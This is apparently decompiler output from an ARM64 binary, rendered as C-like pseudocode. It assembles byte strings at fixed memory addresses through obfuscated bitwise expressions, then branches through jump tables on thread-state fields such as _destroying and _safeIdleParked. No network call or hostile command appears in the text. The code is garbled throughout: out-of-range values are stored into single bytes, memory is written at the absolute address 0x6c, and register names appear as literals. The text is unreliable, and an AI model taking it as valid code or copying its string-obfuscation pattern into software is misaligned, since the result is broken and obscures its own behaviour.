    *(uint8_t *)(0x101fa06b0 + 0x14) = 0x65;  /* 0x1013c3b18 */
    *(uint8_t *)(0x101fa06b0 + 0x15) = (0x52 & ~ 0x3c) | 0x2c;  /* 0x1013c3b34 */
    *(uint8_t *)(0x101fa06b0 + 0x16) = 0x64;  /* 0x1013c3b40 */
    *(uint8_t *)(0x101fa06b0 + 0x17) = 0x9e & (0x73 | ~ 0x1a);  /* 0x1013c3b60 */
    *(uint8_t *)(0x101fa06b0 + 0x18) = 0x7f;  /* 0x1013c3b78 */
    *(uint8_t *)(0x101fa06b0 + 0x19) = 0x67;  /* 0x1013c3b88 */
    *(uint8_t *)(0x101fa06b0 + 0x1a) = 0x3a;  /* 0x1013c3b98 */
    *(uint8_t *)(0x101fa06b0 + 0x1b) = 0xc8 | (0x37 & ~ 0xe8);  /* 0x1013c3bb8 */
    *(uint8_t *)(0x101fa06b0 + 0x1c) = 0x6f;  /* 0x1013c3bc8 */
    *(uint8_t *)(0x101fa06b0 + 0x1d) = 0x72;  /* 0x1013c3bd4 */
    *(uint8_t *)(0x101fa06b0 + 0x1e) = 0x69;  /* 0x1013c3be4 */
    *(uint8_t *)(0x101fa06b0 + 0x1f) = 0x67;  /* 0x1013c3bf0 */
    *(uint8_t *)(0x101fa06b0 + 0x20) = 0x69;  /* 0x1013c3c00 */
    *(uint8_t *)(0x101fa06b0 + 0x21) = (0x1c & ~ 0xdf) | 0xc3 ^ 0xad;  /* 0x1013c3c1c */
    *(uint8_t *)(0x101fa06b0 + 0x22) = 0x61;  /* 0x1013c3c30 */
    *(uint8_t *)(0x101fa06b0 + 0x23) = 0x6c;  /* 0x1013c3c40 */
    *(uint8_t *)(0x101fa06b0 + 0x24) = 0x2e;  /* 0x1013c3c54 */
    *(uint8_t *)(0x101fa06b0 + 0x25) = (0x40 & ~ 0x34) | 0x34;  /* 0x1013c3c6c */
    *(uint8_t *)(0x101fa06b0 + 0x26) = 0x68;  /* 0x1013c3c78 */
    *(uint8_t *)(0x101fa06b0 + 0x27) = 0x7e;  /* 0x1013c3c8c */
    *(uint8_t *)(0x101fa06b0 + 0x28) = (0x5e & ~ 0x6c) | 0x20 ^ 0x57;  /* 0x1013c3cb0 */
    *(uint8_t *)(0x101fa06b0 + 0x29) = 0x61;  /* 0x1013c3cc0 */
    *(uint8_t *)(0x101fa06b0 + 0x2a) = 0x64;  /* 0x1013c3ccc */
    *(uint8_t *)(0x101fa06b0 + 0x2b) = 0x2a;  /* 0x1013c3ce0 */
    *(uint8_t *)(0x101fa06b0 + 0x2c) = 0x7f;  /* 0x1013c3cf8 */
    *(uint8_t *)(0x101fa06b0 + 0x2d) = (0x7b & ~ 0x1a) | 0x0;  /* 0x1013c3d14 */
    *(uint8_t *)(0x101fa06b0 + 0x2e) = 0x77;  /* 0x1013c3d2c */
    *(uint8_t *)(0x101fa06b0 + 0x2f) = 0xffffff20;  /* 0x1013c3d38 */
    *(uint8_t *)(0x101fa06b0 + 0x30) = 0x6e;  /* 0x1013c3d4c */
    *(uint8_t *)(0x101fa06b0 + 0x31) = (0x1b & ~ 0xff) | 0xe4 ^ 0x8b;  /* 0x1013c3d6c */
    *(uint8_t *)(0x101fa06b0 + 0x32) = 0x55555574;  /* 0x1013c3d78 */
    *(uint8_t *)(0x101fa06b0 + 0x33) = 0xcccccc20;  /* 0x1013c3d84 */
    *(uint8_t *)(0x101fa06b0 + 0x34) = (0xaf & ~ 0xdd) | 0x50;  /* 0x1013c3da0 */
    *(uint8_t *)(0x101fa06b0 + 0x35) = 0x9b & (0x64 | ~ 0x1);  /* 0x1013c3dc0 */
    *(uint8_t *)(0x101fa06b0 + 0x36) = 0x73;  /* 0x1013c3dd4 */
    *(uint8_t *)(0x101fa06b0 + 0x37) = 0xbb & (0x45 | ~ 0x31);  /* 0x1013c3df4 */
    *(uint8_t *)(0x101fa06b0 + 0x38) = 0x80 | (0x31 & ~ 0xa1);  /* 0x1013c3e18 */
    *(uint8_t *)(0x101fa06b0 + 0x39) = 0x7a;  /* 0x1013c3e30 */
    *(uint8_t *)(0x101fa06b0 + 0x3a) = 0x65;  /* 0x1013c3e40 */
    *(uint8_t *)(0x101fa06b0 + 0x3b) = 0x64;  /* 0x1013c3e50 */
    *(uint8_t *)(0x101fa06b0 + 0x3c) = (0xb5 & ~ 0x92) | 0x2 ^ 0x9;  /* 0x1013c3e74 */
    *(uint8_t *)(0x101fa06b0 + 0x3d) = (0x15 | ~ 0xea) & 0xea;  /* 0x1013c3e90 */
    *(uint8_t *)(0x101fa05bc) = 0x6d;  /* 0x1013c3eb0 */
    *(uint8_t *)(0x101fa05bc + 0x1) = 0x7f;  /* 0x1013c3ec4 */
    *(uint8_t *)(0x101fa05bc + 0x2) = 0x7f;  /* 0x1013c3ed8 */
    *(uint8_t *)(0x101fa05bc + 0x3) = 0x6d;  /* 0x1013c3eec */
    *(uint8_t *)(0x101fa05bc + 0x4) = 0x61;  /* 0x1013c3ef8 */
    /* 0x1013c3f04: bfxil w0, w11, #0, #2 */
    *(uint8_t *)(0x101fa05bc + 0x5) = 0x8c;  /* 0x1013c3f08 */
    *(uint8_t *)(0x101fa05bc + 0x6) = 0x0;  /* 0x1013c3f18 */
    *(uint8_t *)(0x101fa0620) = 0x52;  /* 0x1013c3f38 */
    *(uint8_t *)(0x101fa0620 + 0x1) = 0x75;  /* 0x1013c3f50 */
    *(uint8_t *)(0x101fa0620 + 0x2) = (0xbc & ~ 0xd1) | 0x41;  /* 0x1013c3f6c */
    *(uint8_t *)(0x101fa0620 + 0x3) = (0x6e & ~ 0x1) | 0x1;  /* 0x1013c3f88 */
    *(uint8_t *)(0x101fa0620 + 0x4) = (0x17 & ~ 0xba) | 0xa8 ^ 0xd9;  /* 0x1013c3fac */
    *(uint8_t *)(0x101fa0620 + 0x5) = (0xe2 & ~ 0x78) | 0x18;  /* 0x1013c3fc8 */
    *(uint8_t *)(0x101fa0620 + 0x6) = 0x63;  /* 0x1013c3fdc */
    *(uint8_t *)(0x101fa0620 + 0x7) = 0x67;  /* 0x1013c3ff8 */
    *(uint8_t *)(0x101fa0620 + 0x8) = 0xffffffffffffffef;  /* 0x1013c400c */
    *(uint8_t *)(0x101fa0620 + 0x9) = 0xffffff6c;  /* 0x1013c4018 */
    *(uint8_t *)(0x101fa0620 + 0xa) = 0x70;  /* 0x1013c402c */
    *(uint8_t *)(0x101fa0620 + 0xb) = 0x63;  /* 0x1013c403c */
    *(uint8_t *)(0x101fa0620 + 0xc) = 0x5555556c;  /* 0x1013c4048 */
    *(uint8_t *)(0x101fa0620 + 0xd) = (0x16 | ~ 0x8c) & 0xed;  /* 0x1013c4060 */
    *(uint8_t *)(0x101fa0620 + 0xe) = 0x9e & (0x73 | ~ 0x12);  /* 0x1013c4078 */
    *(uint8_t *)(0x101fa0620 + 0xf) = 0x6e;  /* 0x1013c4084 */
    *(uint8_t *)(0x101fa0620 + 0x10) = 0xaaaaaa75;  /* 0x1013c4090 */
    *(uint8_t *)(0x101fa0620 + 0x11) = 0x70;  /* 0x1013c40a4 */
    *(uint8_t *)(0x101fa0620 + 0x12) = 0x20;  /* 0x1013c40b4 */
    *(uint8_t *)(0x101fa0620 + 0x13) = 0x70;  /* 0x1013c40c0 */
    *(uint8_t *)(0x101fa0620 + 0x14) = 0x65;  /* 0x1013c40cc */
    *(uint8_t *)(0x101fa0620 + 0x15) = 0xffffff6e;  /* 0x1013c40d8 */
    *(uint8_t *)(0x101fa0620 + 0x16) = 0x64;  /* 0x1013c40e8 */
    *(uint8_t *)(0x101fa0620 + 0x17) = (0x84 & ~ 0xed) | 0x69;  /* 0x1013c40fc */
    *(uint8_t *)(0x101fa0620 + 0x18) = 0x11 | (0xe6 & ~ 0x77);  /* 0x1013c411c */
    *(uint8_t *)(0x101fa0620 + 0x19) = (0x4e & ~ 0x29) | 0x21;  /* 0x1013c4134 */
    *(uint8_t *)(0x101fa0620 + 0x1a) = 0xffffff3a;  /* 0x1013c4140 */
    *(uint8_t *)(0x101fa0620 + 0x1b) = (0x1a | ~ 0xc5) & 0xe5;  /* 0x1013c4158 */
    *(uint8_t *)(0x101fa0620 + 0x1c) = (0x6 & ~ 0x74) | 0x70;  /* 0x1013c4170 */
    *(uint8_t *)(0x101fa0620 + 0x1d) = 0x65;  /* 0x1013c4180 */
    *(uint8_t *)(0x101fa0620 + 0x1e) = 0x6f;  /* 0x1013c4198 */
    *(uint8_t *)(0x101fa0620 + 0x1f) = 0x90 | (0x9 & ~ 0x99);  /* 0x1013c41b0 */
    *(uint8_t *)(0x101fa0620 + 0x20) = 0x74;  /* 0x1013c41bc */
    *(uint8_t *)(0x101fa0620 + 0x21) = 0x65;  /* 0x1013c41c8 */
    *(uint8_t *)(0x101fa0620 + 0x22) = 0x20;  /* 0x1013c41d8 */
    *(uint8_t *)(0x101fa0620 + 0x23) = (0x24 & ~ 0x50) | 0x50;  /* 0x1013c41ec */
    *(uint8_t *)(0x101fa0620 + 0x24) = 0x7a;  /* 0x1013c4204 */
    *(uint8_t *)(0x101fa0620 + 0x25) = 0x72;  /* 0x1013c4214 */
    *(uint8_t *)(0x101fa0620 + 0x26) = 0xa2;  /* 0x1013c422c */
    *(uint8_t *)(0x101fa0620 + 0x27) = 0x61;  /* 0x1013c4238 */
    *(uint8_t *)(0x101fa0620 + 0x28) = 0x64;  /* 0x1013c4248 */
    *(uint8_t *)(0x101fa0620 + 0x29) = 0x3a;  /* 0x1013c4260 */
    *(uint8_t *)(0x101fa0620 + 0x2a) = 0x65;  /* 0x1013c426c */
    *(uint8_t *)(0x101fa0620 + 0x2b) = 0xffffff78;  /* 0x1013c4278 */
    *(uint8_t *)(0x101fa0620 + 0x2c) = 0x69;  /* 0x1013c428c */
    *(uint8_t *)(0x101fa0620 + 0x2d) = 0x74;  /* 0x1013c429c */
    *(uint8_t *)(0x101fa0620 + 0x2e) = 0x20;  /* 0x1013c42ac */
    *(uint8_t *)(0x101fa0620 + 0x2f) = 0x77;  /* 0x1013c42c4 */
    *(uint8_t *)(0x101fa0620 + 0x30) = 0x61;  /* 0x1013c42d4 */
    *(uint8_t *)(0x101fa0620 + 0x31) = 0x73;  /* 0x1013c42e8 */
    *(uint8_t *)(0x101fa0620 + 0x32) = (0x53 & ~ 0x73) | 0x20;  /* 0x1013c4300 */
    /* 0x1013c430c: bfxil w8, w11, #0, #5 */
    *(uint8_t *)(0x101fa0620 + 0x33) = 0x71;  /* 0x1013c4310 */
    *(uint8_t *)(0x101fa0620 + 0x34) = 0x6f;  /* 0x1013c4320 */
    *(uint8_t *)(0x101fa0620 + 0x35) = 0xffffff74;  /* 0x1013c432c */
    *(uint8_t *)(0x101fa0620 + 0x36) = 0x20;  /* 0x1013c4338 */
    *(uint8_t *)(0x101fa0620 + 0x37) = 0x10 | (0xad & ~ 0x31);  /* 0x1013c4354 */
    *(uint8_t *)(0x101fa0620 + 0x38) = 0x7f;  /* 0x1013c4368 */
    *(uint8_t *)(0x101fa0620 + 0x39) = 0x6e;  /* 0x1013c4380 */
    *(uint8_t *)(0x101fa0620 + 0x3a) = 0x76;  /* 0x1013c4394 */
    *(uint8_t *)(0x101fa0620 + 0x3b) = 0x69;  /* 0x1013c43a0 */
    *(uint8_t *)(0x101fa0620 + 0x3c) = 0x72;  /* 0x1013c43ac */
    *(uint8_t *)(0x101fa0620 + 0x3d) = 0x6d;  /* 0x1013c43b8 */
    *(uint8_t *)(0x101fa0620 + 0x3e) = 0x65;  /* 0x1013c43c4 */
    *(uint8_t *)(0x101fa0620 + 0x3f) = 0xbf & (0x5a | ~ 0x3e);  /* 0x1013c43e0 */
    *(uint8_t *)(0x101fa0620 + 0x40) = 0xd1 & (0x2f | ~ 0x1);  /* 0x1013c4400 */
    *(uint8_t *)(0x101fa0620 + 0x41) = 0xcc;  /* 0x1013c441c */
    *(uint8_t *)(0x101fa0570) = (0x67 & ~ 0x24) | 0x0 ^ 0x11111111;  /* 0x1013c444c */
    *(uint8_t *)(0x101fa0570 + 0x1) = 0x15;  /* 0x1013c4468 */
    *(uint8_t *)(0x101fa0570 + 0x2) = 0x6d;  /* 0x1013c4478 */
    *(uint8_t *)(0x101fa0570 + 0x3) = 0x6f;  /* 0x1013c4484 */
    *(uint8_t *)(0x101fa0570 + 0x4) = (0xa & ~ 0x7e) | 0x74;  /* 0x1013c44a0 */
    *(uint8_t *)(0x101fa0570 + 0x5) = 0x65;  /* 0x1013c44b0 */
    *(uint8_t *)(0x101fa0570 + 0x6) = (0xbc & ~ 0xff) | 0x43;  /* 0x1013c44c4 */
    *(uint8_t *)(0x101fa0570 + 0x7) = 0xffffff61;  /* 0x1013c44d0 */
    *(uint8_t *)(0x101fa0570 + 0x8) = 0x6c;  /* 0x1013c44e0 */
    *(uint8_t *)(0x101fa0570 + 0x9) = 0xac;  /* 0x1013c44f8 */
    *(uint8_t *)(0x101fa0570 + 0xa) = 0xffffff20;  /* 0x1013c4504 */
    *(uint8_t *)(0x101fa0570 + 0xb) = 0x63;  /* 0x1013c4514 */
    *(uint8_t *)(0x101fa0570 + 0xc) = 0x6c;  /* 0x1013c4524 */
    *(uint8_t *)(0x101fa0570 + 0xd) = 0x67;  /* 0x1013c4538 */
    *(uint8_t *)(0x101fa0570 + 0xe) = 0x61;  /* 0x1013c4548 */
    *(uint8_t *)(0x101fa0570 + 0xf) = 0xffffffffffffffef;  /* 0x1013c455c */
    *(uint8_t *)(0x101fa0570 + 0x10) = 0x75;  /* 0x1013c456c */
    *(uint8_t *)(0x101fa0570 + 0x11) = 0x7c;  /* 0x1013c4580 */
    *(uint8_t *)(0x101fa0570 + 0x12) = 0x20;  /* 0x1013c4590 */
    *(uint8_t *)(0x101fa0570 + 0x13) = 0x84 | (0x6b & ~ 0xe4);  /* 0x1013c45b0 */
    *(uint8_t *)(0x101fa0570 + 0x14) = (0x8d & ~ 0x63) | 0x62 ^ 0x8b;  /* 0x1013c45d4 */
    *(uint8_t *)(0x101fa0570 + 0x15) = 0x6e;  /* 0x1013c45e0 */
    *(uint8_t *)(0x101fa0570 + 0x16) = (0x65 & ~ 0x1) | 0x0;  /* 0x1013c45fc */
    *(uint8_t *)(0x101fa0570 + 0x17) = 0x6b;  /* 0x1013c4614 */
    *(uint8_t *)(0x101fa0570 + 0x18) = 0x8888886e;  /* 0x1013c4620 */
    *(uint8_t *)(0x101fa0570 + 0x19) = 0x6f;  /* 0x1013c4634 */
    *(uint8_t *)(0x101fa0570 + 0x1a) = 0x3a;  /* 0x1013c4648 */
    *(uint8_t *)(0x101fa0570 + 0x1b) = (0xa3 & ~ 0x83) | 0x0;  /* 0x1013c4660 */
    *(uint8_t *)(0x101fa0570 + 0x1c) = 0x73;  /* 0x1013c466c */
    *(uint8_t *)(0x101fa0570 + 0x1d) = 0x61;  /* 0x1013c4678 */
    *(uint8_t *)(0x101fa0570 + 0x1e) = 0x66;  /* 0x1013c4684 */
    *(uint8_t *)(0x101fa0570 + 0x1f) = (0x52 & ~ 0xfc) | 0xac ^ 0xcb;  /* 0x1013c46a0 */
    *(uint8_t *)(0x101fa0570 + 0x20) = 0x11111120;  /* 0x1013c46ac */
    *(uint8_t *)(0x101fa0570 + 0x21) = (0x2b & ~ 0x49) | 0x40 ^ 0xb;  /* 0x1013c46d0 */
    *(uint8_t *)(0x101fa0570 + 0x22) = 0x44444464;  /* 0x1013c46dc */
    *(uint8_t *)(0x101fa0570 + 0x23) = (0x42 & ~ 0x2e) | 0x2c;  /* 0x1013c46f8 */
    *(uint8_t *)(0x101fa0570 + 0x24) = 0x8 | (0xb2 & ~ 0x28);  /* 0x1013c4714 */
    *(uint8_t *)(0x101fa0570 + 0x25) = 0x3e;  /* 0x1013c4728 */
    *(uint8_t *)(0x101fa0570 + 0x26) = 0x74;  /* 0x1013c4738 */
    *(uint8_t *)(0x101fa0570 + 0x27) = 0x16 | (0xa1 & ~ 0x36);  /* 0x1013c4754 */
    *(uint8_t *)(0x101fa0570 + 0x28) = 0x72;  /* 0x1013c4760 */
    *(uint8_t *)(0x101fa0570 + 0x29) = (0x3b & ~ 0x5e) | 0x44;  /* 0x1013c477c */
    *(uint8_t *)(0x101fa0570 + 0x2a) = 0x6b;  /* 0x1013c4790 */
    *(uint8_t *)(0x101fa0570 + 0x2b) = 0x64;  /* 0x1013c47a4 */
    *(uint8_t *)(0x101fa0570 + 0x2c) = 0x20;  /* 0x1013c47b4 */
    *(uint8_t *)(0x101fa0570 + 0x2d) = 0x65;  /* 0x1013c47c4 */
    *(uint8_t *)(0x101fa0570 + 0x2e) = (0x2a | ~ 0xad) & 0xfd;  /* 0x1013c47dc */
    *(uint8_t *)(0x101fa0570 + 0x2f) = (0xad & ~ 0xc4) | 0x40;  /* 0x1013c47f0 */
    *(uint8_t *)(0x101fa0570 + 0x30) = 0x74;  /* 0x1013c47fc */
    *(uint8_t *)(0x101fa0570 + 0x31) = 0xff & (0x46 | ~ 0x66);  /* 0x1013c481c */
    *(uint8_t *)(0x101fa0570 + 0x32) = 0x77;  /* 0x1013c4828 */
    *(uint8_t *)(0x101fa0570 + 0x33) = (0xc4 & ~ 0xa5) | 0x21;  /* 0x1013c483c */
    *(uint8_t *)(0x101fa0570 + 0x34) = 0xac;  /* 0x1013c4854 */
    *(uint8_t *)(0x101fa0570 + 0x35) = (0xe5 & ~ 0xc5) | 0x0;  /* 0x1013c4870 */
    *(uint8_t *)(0x101fa0570 + 0x36) = 0x6e;  /* 0x1013c487c */
    *(uint8_t *)(0x101fa0570 + 0x37) = 0x6f;  /* 0x1013c4894 */
    *(uint8_t *)(0x101fa0570 + 0x38) = 0xffffff74;  /* 0x1013c48a0 */
    *(uint8_t *)(0x101fa0570 + 0x39) = 0x20;  /* 0x1013c48ac */
    *(uint8_t *)(0x101fa0570 + 0x3a) = 0x27;  /* 0x1013c48cc */
    *(uint8_t *)(0x101fa0570 + 0x3b) = 0xffffffffffffffef;  /* 0x1013c48e0 */
    *(uint8_t *)(0x101fa0570 + 0x3c) = (0x2b & ~ 0x45) | 0x44;  /* 0x1013c48f4 */
    *(uint8_t *)(0x101fa0570 + 0x3d) = 0x66;  /* 0x1013c4904 */
    *(uint8_t *)(0x101fa0570 + 0x3e) = (0xfa & ~ 0xad) | 0x5 ^ 0x3e;  /* 0x1013c4924 */
    *(uint8_t *)(0x101fa0570 + 0x3f) = 0x7b;  /* 0x1013c4938 */
    *(uint8_t *)(0x101fa0570 + 0x40) = (0x93 & ~ 0xfe) | 0x6c;  /* 0x1013c4950 */
    *(uint8_t *)(0x101fa0570 + 0x41) = 0x65;  /* 0x1013c495c */
    *(uint8_t *)(0x101fa0570 + 0x42) = (0x54 & ~ 0x30) | 0x20;  /* 0x1013c4978 */
    *(uint8_t *)(0x101fa0570 + 0x43) = 0xc0 | (0x1b & ~ 0xca);  /* 0x1013c4994 */
    *(uint8_t *)(0x101fa0570 + 0x44) = 0x33;  /* 0x1013c49b0 */
    *(uint8_t *)(0x101fa04d0) = 0x52;  /* 0x1013c49c8 */
    *(uint8_t *)(0x101fa04d0 + 0x1) = (0x19 & ~ 0x7c) | 0x64;  /* 0x1013c49e0 */
    *(uint8_t *)(0x101fa04d0 + 0x2) = 0xffffff6d;  /* 0x1013c49ec */
    *(uint8_t *)(0x101fa04d0 + 0x3) = 0x6f;  /* 0x1013c4a00 */
    *(uint8_t *)(0x101fa04d0 + 0x4) = 0x74;  /* 0x1013c4a0c */
    *(uint8_t *)(0x101fa04d0 + 0x5) = 0x65;  /* 0x1013c4a18 */
    *(uint8_t *)(0x101fa04d0 + 0x6) = 0x5f;  /* 0x1013c4a30 */
    *(uint8_t *)(0x101fa04d0 + 0x7) = 0x61;  /* 0x1013c4a40 */
    *(uint8_t *)(0x101fa04d0 + 0x8) = 0x6c;  /* 0x1013c4a4c */
    *(uint8_t *)(0x101fa04d0 + 0x9) = 0x6c;  /* 0x1013c4a60 */
    *(uint8_t *)(0x101fa04d0 + 0xa) = (0x28 & ~ 0x66) | 0x46 ^ 0x6e;  /* 0x1013c4a80 */
    *(uint8_t *)(0x101fa04d0 + 0xb) = 0x63;  /* 0x1013c4a8c */
    *(uint8_t *)(0x101fa04d0 + 0xc) = 0x6c;  /* 0x1013c4a98 */
    *(uint8_t *)(0x101fa04d0 + 0xd) = (0x65 & ~ 0x0) | 0x0;  /* 0x1013c4aac */
    *(uint8_t *)(0x101fa04d0 + 0xe) = 0x71;  /* 0x1013c4ac0 */
    *(uint8_t *)(0x101fa04d0 + 0xf) = 0xffffff6e;  /* 0x1013c4acc */
    *(uint8_t *)(0x101fa04d0 + 0x10) = 0x7d;  /* 0x1013c4ae4 */
    *(uint8_t *)(0x101fa04d0 + 0x11) = 0x78;  /* 0x1013c4b00 */
    *(uint8_t *)(0x101fa04d0 + 0x12) = 0x20;  /* 0x1013c4b0c */
    *(uint8_t *)(0x101fa04d0 + 0x13) = (0x6c | ~ 0xe3) & 0xf3;  /* 0x1013c4b24 */
    *(uint8_t *)(0x101fa04d0 + 0x14) = 0x65;  /* 0x1013c4b38 */
    *(uint8_t *)(0x101fa04d0 + 0x15) = (0x17 & ~ 0x79) | 0x68;  /* 0x1013c4b54 */
    *(uint8_t *)(0x101fa04d0 + 0x16) = 0x64;  /* 0x1013c4b60 */
    *(uint8_t *)(0x101fa04d0 + 0x17) = 0x69;  /* 0x1013c4b6c */
    *(uint8_t *)(0x101fa04d0 + 0x18) = 0x6e;  /* 0x1013c4b7c */
    *(uint8_t *)(0x101fa04d0 + 0x19) = 0x67;  /* 0x1013c4b8c */
    *(uint8_t *)(0x101fa04d0 + 0x1a) = 0x3a;  /* 0x1013c4b98 */
    *(uint8_t *)(0x101fa04d0 + 0x1b) = 0x20;  /* 0x1013c4ba8 */
    *(uint8_t *)(0x101fa04d0 + 0x1c) = 0x73;  /* 0x1013c4bbc */
    *(uint8_t *)(0x101fa04d0 + 0x1d) = 0x61;  /* 0x1013c4bc8 */
    *(uint8_t *)(0x101fa04d0 + 0x1e) = (0xc5 & ~ 0xa3) | 0x22;  /* 0x1013c4be0 */
    *(uint8_t *)(0x101fa04d0 + 0x1f) = (0x15 & ~ 0x70) | 0x60;  /* 0x1013c4bfc */
    *(uint8_t *)(0x101fa04d0 + 0x20) = (0x72 & ~ 0x90) | 0x80 ^ 0xc2;  /* 0x1013c4c1c */
    *(uint8_t *)(0x101fa04d0 + 0x21) = 0x69;  /* 0x1013c4c2c */
    *(uint8_t *)(0x101fa04d0 + 0x22) = 0xffffffffffffffe7;  /* 0x1013c4c40 */
    *(uint8_t *)(0x101fa04d0 + 0x23) = 0x6c;  /* 0x1013c4c50 */
    *(uint8_t *)(0x101fa04d0 + 0x24) = 0xfe & (0x91 | ~ 0xf4);  /* 0x1013c4c6c */
    *(uint8_t *)(0x101fa04d0 + 0x25) = 0x20;  /* 0x1013c4c80 */
    *(uint8_t *)(0x101fa04d0 + 0x26) = (0x23 & ~ 0x57) | 0x54 ^ 0x7;  /* 0x1013c4ca0 */
    *(uint8_t *)(0x101fa04d0 + 0x27) = (0x3a & ~ 0x7) | 0x5 ^ 0x5c;  /* 0x1013c4cb8 */
    *(uint8_t *)(0x101fa04d0 + 0x28) = 0x76;  /* 0x1013c4cc8 */
    *(uint8_t *)(0x101fa04d0 + 0x29) = 0x65;  /* 0x1013c4cdc */
    *(uint8_t *)(0x101fa04d0 + 0x2a) = 0x64;  /* 0x1013c4cec */
    *(uint8_t *)(0x101fa04d0 + 0x2b) = 0xff & (0x58 | ~ 0x78);  /* 0x1013c4d0c */
    *(uint8_t *)(0x101fa04d0 + 0x2c) = 0xe2;  /* 0x1013c4d28 */
    *(uint8_t *)(0x101fa04d0 + 0x2d) = 0xcccccc78;  /* 0x1013c4d34 */
    *(uint8_t *)(0x101fa04d0 + 0x2e) = 0xeeeeee63;  /* 0x1013c4d40 */
    *(uint8_t *)(0x101fa04d0 + 0x2f) = 0x65;  /* 0x1013c4d4c */
    *(uint8_t *)(0x101fa04d0 + 0x30) = 0x70;  /* 0x1013c4d58 */
    *(uint8_t *)(0x101fa04d0 + 0x31) = 0x77;  /* 0x1013c4d6c */
    *(uint8_t *)(0x101fa04d0 + 0x32) = 0x69;  /* 0x1013c4d80 */
    *(uint8_t *)(0x101fa04d0 + 0x33) = 0xb0;  /* 0x1013c4d98 */
    *(uint8_t *)(0x101fa04d0 + 0x34) = 0x6e;  /* 0x1013c4da8 */
    *(uint8_t *)(0x101fa04d0 + 0x35) = 0xfffffffffffffffb;  /* 0x1013c4dbc */
    *(uint8_t *)(0x101fa04d0 + 0x36) = 0x75;  /* 0x1013c4dc8 */
    *(uint8_t *)(0x101fa04d0 + 0x37) = 0x6e;  /* 0x1013c4dd4 */
    *(uint8_t *)(0x101fa04d0 + 0x38) = 0x61;  /* 0x1013c4dec */
    *(uint8_t *)(0x101fa04d0 + 0x39) = 0x76;  /* 0x1013c4dfc */
    *(uint8_t *)(0x101fa04d0 + 0x3a) = 0xbf & (0xca | ~ 0xab);  /* 0x1013c4e14 */
    *(uint8_t *)(0x101fa04d0 + 0x3b) = (0x4f & ~ 0x90) | 0x90 ^ 0xb6;  /* 0x1013c4e30 */
    *(uint8_t *)(0x101fa04d0 + 0x3c) = 0x93;  /* 0x1013c4e40 */
    *(uint8_t *)(0x101fa04d0 + 0x3d) = 0x61;  /* 0x1013c4e4c */
    *(uint8_t *)(0x101fa04d0 + 0x3e) = 0x62;  /* 0x1013c4e58 */
    *(uint8_t *)(0x101fa04d0 + 0x3f) = 0x6c;  /* 0x1013c4e6c */
    *(uint8_t *)(0x101fa04d0 + 0x40) = (0x21 & ~ 0xd7) | 0xd6 ^ 0x93;  /* 0x1013c4e94 */
    *(uint8_t *)(0x101fa04d0 + 0x41) = 0x7e;  /* 0x1013c4ea8 */
    *(uint8_t *)(0x101fa04d0 + 0x42) = 0x0;  /* 0x1013c4eb4 */
    *(uint64_t *)(0x102083f20) = 0x1;  /* 0x1013c4ebc */
    *(uint64_t *)(frame + 0x434) = self->_destroying;  /* 0x1013c4ed4 */
    goto *(dispatch_101fa4ee0[self->_destroying]);  /* table 101fa4ee0, 64 entries; first: 0x1013c4ee8, 0x1013c5010, 0x1013c4f08, 0x1013c4f3c, 0x1013c4ff4, 0x1013c4f54 ... */  /* 0x1013c4ee4 */
    self->_destroying = 0x101;  /* 0x1013c4eec */
    *(uint64_t *)(frame + 0x424) = self->_safeIdleParked;  /* 0x1013c4ef4 */
    goto *(dispatch_101fa4ef0[self->_safeIdleParked]);  /* table 101fa4ef0, 64 entries; first: 0x1013c4f08, 0x1013c4f3c, 0x1013c4ff4, 0x1013c4f54, 0x1013c4f74, 0x1013c4ff4 ... */  /* 0x1013c4f04 */
    *(uint64_t *)(frame + 0x3b4) = (self->_creatingExtraThread) | (self->_extraThreadExitConfirmed) & 0x1;  /* 0x1013c4f18 */
    goto *(dispatch_101fa4f30[(self->_creatingExtraThread) | (self->_extraThreadExitConfirmed) & 0x1]);  /* table 101fa4f30, 64 entries; first: 0x1013c4f30, 0x1013c5040, 0x1013c5078, 0x1013c5090, 0x1013c50b0, 0x1013c50bc ... */  /* 0x1013c4f2c */
    goto L_1013c5054;  /* 0x1013c4f38 */
L_1013c4f3c:;
    *(uint64_t *)(frame + 0x414) = self->_safeIdleHasException;  /* 0x1013c4f40 */
    goto *(dispatch_101fa4f00[self->_safeIdleHasException]);  /* table 101fa4f00, 64 entries; first: 0x1013c4ff4, 0x1013c4f54, 0x1013c4f74, 0x1013c4ff4, 0x1013c4fe0, 0x1013c5018 ... */  /* 0x1013c4f50 */
    *(uint64_t *)(frame + 0x404) = 0x0;  /* 0x1013c4f60 */
    goto L_1013c4f74;  /* dispatch[0] */  /* 0x1013c4f70 */
    _memcpy(frame + 0x0, 0x6c, 0x160);  /* 0x1013c4f80 */
    /* 0x1013c4f84: movi v0.2d, #0000000000000000 */
    *(uint64_t *)(0x6c) = q0;  /* 0x1013c4f88 */
    *(uint64_t *)(0x6c + 0x8) = q0;  /* 0x1013c4f88 */
    *(uint64_t *)(0x6c + 0x20) = q0;  /* 0x1013c4f8c */
    *(uint64_t *)(0x6c + 0x28) = q0;  /* 0x1013c4f8c */
    *(uint64_t *)(0x6c + 0x40) = q0;  /* 0x1013c4f90 */
    *(uint64_t *)(0x6c + 0x48) = q0;  /* 0x1013c4f90 */
    *(uint64_t *)(0x6c + 0x60) = q0;  /* 0x1013c4f94 */
    *(uint64_t *)(0x6c + 0x68) = q0;  /* 0x1013c4f94 */
    *(uint64_t *)(0x6c + 0x80) = q0;  /* 0x1013c4f98 */
    *(uint64_t *)(0x6c + 0x88) = q0;  /* 0x1013c4f98 */
    *(uint64_t *)(0x6c + 0xa0) = q0;  /* 0x1013c4f9c */
    *(uint64_t *)(0x6c + 0xa8) = q0;  /* 0x1013c4f9c */
    *(uint64_t *)(0x6c + 0xc0) = q0;  /* 0x1013c4fa0 */
    *(uint64_t *)(0x6c + 0xc8) = q0;  /* 0x1013c4fa0 */
    *(uint64_t *)(0x6c + 0xe0) = q0;  /* 0x1013c4fa4 */
    *(uint64_t *)(0x6c + 0xe8) = q0;  /* 0x1013c4fa4 */
    *(uint64_t *)(0x6c + 0x100) = q0;  /* 0x1013c4fa8 */
    *(uint64_t *)(0x6c + 0x108) = q0;  /* 0x1013c4fa8 */
    *(uint64_t *)(0x6c + 0x120) = q0;  /* 0x1013c4fac */
    *(uint64_t *)(0x6c + 0x128) = q0;  /* 0x1013c4fac */
    *(uint64_t *)(0x6c + 0x140) = q0;  /* 0x1013c4fb0 */
    *(uint64_t *)(0x6c + 0x148) = q0;  /* 0x1013c4fb0 */
    self->_safeIdleParked = 0;  /* 0x1013c4fb4 */
